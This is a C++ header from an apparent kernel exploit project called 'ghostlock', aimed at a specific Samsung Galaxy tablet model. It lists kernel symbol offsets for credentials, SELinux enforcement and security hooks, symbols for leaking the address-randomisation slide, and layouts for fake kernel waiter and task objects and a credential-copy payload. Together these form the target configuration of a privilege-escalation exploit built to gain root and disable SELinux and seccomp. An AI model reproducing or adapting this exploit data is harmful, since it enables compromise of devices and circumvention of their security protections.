#ifndef TARGET_H
#define TARGET_H

#include "kernel/target_constants.hpp"

/*
 * Compiled-in target geometry for Samsung Galaxy Tab A9+ 5G (SM-X216B / gta9p)
 * Incorporating Galaxy diagnosis / X216B offsets.
 */

namespace ghostlock::kernel {
    inline constexpr const char *BUILD_VARIANT_LABEL = "ghostlock_gta9p_galaxy";

    /* Kernel address layout */
    inline constexpr std::uintptr_t KIMAGE_TEXT_BASE = 0xffffffc008000000ULL;
    inline constexpr std::uintptr_t MTK_VADDR_BASE = target::address::kMtkVirtualBase;
    inline constexpr std::uintptr_t P0_PAGE_OFFSET = 0xffffff8000000000ULL;
    inline constexpr std::uintptr_t P0_PHYS_OFFSET = 0x80000000ULL;             /* 2147483648 */
    inline constexpr std::uintptr_t KERNELSNITCH_IDENTITY_START =
            target::address::kKernelSnitchIdentityStart;
    inline constexpr std::uintptr_t KERNELSNITCH_IDENTITY_END =
            target::address::kKernelSnitchIdentityEnd;
    inline constexpr std::uintptr_t DIRECT_MAP_BASE = 0xffffff8000000000ULL;
    inline constexpr std::uintptr_t DIRECT_MAP_END = 0xffffff9000000000ULL;
    inline constexpr std::uintptr_t VMEMMAP_START = 0xfffffffe00000000ULL;

    /* Physical load: 0xa8000000 (GhostLock experimental) / 0x80080000 (Galaxy diagnosis) */
    inline constexpr unsigned long long P0_KERNEL_PHYS_LOAD = 0xa8000000ULL;
    inline constexpr unsigned long long QC_GKI_6_12_PHYS_LOAD = 0xc7800000ULL;
    inline constexpr unsigned long long XRING_KERNEL_PHYS_LOAD = 0x80200000ULL;

    /* Symbol offsets verified from SM-X216B kallsyms */
    inline constexpr unsigned long long INIT_TASK_OFF = 0x020bf680ULL;          /* 34338432 */
    inline constexpr unsigned long long INIT_CRED_OFF = 0x020d1b28ULL;          /* 34413352 */
    inline constexpr unsigned long long ROOT_TASK_GROUP_OFF = 0x022a9d80ULL;    /* 36347264 */
    inline constexpr unsigned long long SELINUX_ENFORCING_OFF = 0x0237df78ULL;  /* 37216120 */
    inline constexpr unsigned long long SELINUX_BLOB_SIZES_OFF = 0x01641c08ULL; /* 23337992 */
    inline constexpr unsigned long long SECURITY_HOOK_HEADS_OFF = 0x016414f8ULL;/* 23336184 */

    /* KASLR leak symbols */
    inline constexpr unsigned long long SLIDE_NFULNL_LOGGER_OFF = 0x020b29c8ULL;
    inline constexpr unsigned long long SLIDE_LOGGERS_0_1_OFF = 0x020b2918ULL;
    inline constexpr unsigned long long SLIDE_RANDOM_BOOT_ID_DATA_OFF = 0x021d8638ULL;
    inline constexpr unsigned long long SLIDE_SYSCTL_BOOTID_OFF = 0x02460a60ULL;

    /* Kernel addresses */
    inline constexpr unsigned long long INIT_TASK = KIMAGE_TEXT_BASE + INIT_TASK_OFF;
    inline constexpr unsigned long long INIT_CRED = KIMAGE_TEXT_BASE + INIT_CRED_OFF;
    inline constexpr unsigned long long ROOT_TASK_GROUP =
            KIMAGE_TEXT_BASE + ROOT_TASK_GROUP_OFF;
    inline constexpr unsigned long long SELINUX_ENFORCING =
            KIMAGE_TEXT_BASE + SELINUX_ENFORCING_OFF;
    inline constexpr unsigned long long SELINUX_BLOB_SIZES =
            KIMAGE_TEXT_BASE + SELINUX_BLOB_SIZES_OFF;
    inline constexpr unsigned long long SECURITY_HOOK_HEADS =
            KIMAGE_TEXT_BASE + SECURITY_HOOK_HEADS_OFF;
    inline constexpr unsigned long long SLIDE_NFULNL_LOGGER_IMAGE =
            KIMAGE_TEXT_BASE + SLIDE_NFULNL_LOGGER_OFF;
    inline constexpr unsigned long long SLIDE_LOGGERS_0_1_IMAGE =
            KIMAGE_TEXT_BASE + SLIDE_LOGGERS_0_1_OFF;
    inline constexpr unsigned long long SLIDE_RANDOM_BOOT_ID_DATA_IMAGE =
            KIMAGE_TEXT_BASE + SLIDE_RANDOM_BOOT_ID_DATA_OFF;
    inline constexpr unsigned long long SLIDE_INIT_TASK_IMAGE =
            KIMAGE_TEXT_BASE + INIT_TASK_OFF;
    inline constexpr unsigned long long SLIDE_ROOT_TASK_GROUP_IMAGE =
            KIMAGE_TEXT_BASE + ROOT_TASK_GROUP_OFF;
    inline constexpr unsigned long long SLIDE_SYSCTL_BOOTID_IMAGE =
            KIMAGE_TEXT_BASE + SLIDE_SYSCTL_BOOTID_OFF;

    inline constexpr int32_t PSELECT_WAITER_WORD_SHIFT = 1;

    /* Fake waiter and task layouts */
    inline constexpr int32_t FAKE_WAITER_TREE_PRIO_OFF = 0x18;
    inline constexpr int32_t FAKE_WAITER_TREE_DEADLINE_OFF = 0x20;
    inline constexpr int32_t FAKE_WAITER_PI_TREE_ENTRY_OFF = 0x18;
    inline constexpr int32_t FAKE_WAITER_PI_TREE_PRIO_OFF = 0x44;
    inline constexpr int32_t FAKE_WAITER_PI_TREE_DEADLINE_OFF = 0x48;
    inline constexpr int32_t FAKE_WAITER_TASK_OFF = 0x30;
    inline constexpr int32_t FAKE_WAITER_LOCK_OFF = 0x38;
    inline constexpr int32_t FAKE_WAITER_WAKE_STATE_OFF = 0x40;
    inline constexpr int32_t FAKE_WAITER_WW_CTX_OFF = 0x50;

    inline constexpr int32_t FAKE_TASK_USAGE_OFF = 0x40;
    inline constexpr int32_t FAKE_TASK_PRIO_OFF = 0x84;       /* 132 */
    inline constexpr int32_t FAKE_TASK_NORMAL_PRIO_OFF = 0x8c;/* 140 */
    inline constexpr int32_t FAKE_TASK_TASK_GROUP_OFF = 0x348;/* 840 */
    inline constexpr int32_t FAKE_TASK_PI_LOCK_OFF = 0x924;   /* 2340 */
    inline constexpr int32_t FAKE_TASK_PI_WAITERS_OFF = 0x938;/* 2360 */
    inline constexpr int32_t FAKE_TASK_PI_TOP_TASK_OFF = 0x948;/* 2376 */
    inline constexpr int32_t FAKE_TASK_PI_BLOCKED_ON_OFF = 0x950;/* 2384 */

    inline constexpr int32_t TASK_PID_OFF = 0x630;            /* 1584 */
    inline constexpr int32_t TASK_TGID_OFF = 0x634;           /* 1588 */
    inline constexpr int32_t TASK_ATOMIC_FLAGS_OFF = 0x5f0;   /* 1520 */
    inline constexpr int32_t TASK_REAL_CRED_OFF = 0x830;      /* 2096 */
    inline constexpr int32_t TASK_CRED_OFF = 0x838;           /* 2104 */
    inline constexpr int32_t TASK_COMM_OFF = 0x848;           /* 2120 */
    inline constexpr int32_t TASK_TASKS_OFF = 0x550;          /* 1360 */
    inline constexpr int32_t TASK_THREAD_INFO_FLAGS_OFF = 0x00;
    inline constexpr int32_t TASK_SECCOMP_OFF = 0x900;        /* 2304 */

    inline constexpr int32_t CRED_UID_OFF = 8;
    inline constexpr int32_t CRED_SECUREBITS_OFF = 40;
    inline constexpr int32_t CRED_CAPS_OFF = 48;
    inline constexpr int32_t CRED_SECURITY_OFF = 128;
    inline constexpr int32_t SELINUX_CRED_BLOB_OFF = 0;
    inline constexpr int32_t SELINUX_CRED_OSID_OFF = 0;
    inline constexpr int32_t SELINUX_CRED_SID_OFF = 4;
    inline constexpr int32_t SECCOMP_MODE_OFF = 0x00;
    inline constexpr int32_t SECCOMP_FILTER_COUNT_OFF = 0x04;
    inline constexpr int32_t SECCOMP_FILTER_OFF = 0x08;
    inline constexpr int32_t TIF_SECCOMP_BIT = 11;
    inline constexpr int32_t PFA_NO_NEW_PRIVS_BIT = 0;

    inline constexpr int32_t STRUCT_PAGE_SIZE = 0x40;
    inline constexpr int32_t STRUCT_PAGE_COMPOUND_HEAD_OFF = 0x08;
    inline constexpr int32_t STRUCT_SLAB_CACHE_OFF = 0x08;
    inline constexpr int32_t STRUCT_PAGE_TYPE_OFF = 0x30;

    inline constexpr std::size_t LOCK_OFF = target::payload::kLockOffset;
    inline constexpr std::size_t W0_OFF = target::payload::kWaiterOffset;
    inline constexpr std::size_t FOPS_OFF = target::payload::kFileOperationsOffset;
    inline constexpr std::size_t RIGHT_OFF = target::payload::kRightNodeOffset;
    inline constexpr std::size_t LEFT_OFF = target::payload::kLeftNodeOffset;
    inline constexpr std::size_t FAKE_TASK_OFF = target::payload::kFakeTaskOffset;

    /* W2 payload */
    inline constexpr std::size_t CRED_COPY_OFF = target::payload::kCredentialCopyOffset;

    /* TCP zerocopy payload offsets */
    inline constexpr std::size_t TCP_FAKE_TASK_OFF =
            target::payload::kTcpFakeTaskOffset;
    inline constexpr std::size_t TCP_CRED_COPY_OFF =
            target::payload::kTcpCredentialCopyOffset;
} // namespace ghostlock::kernel

#endif
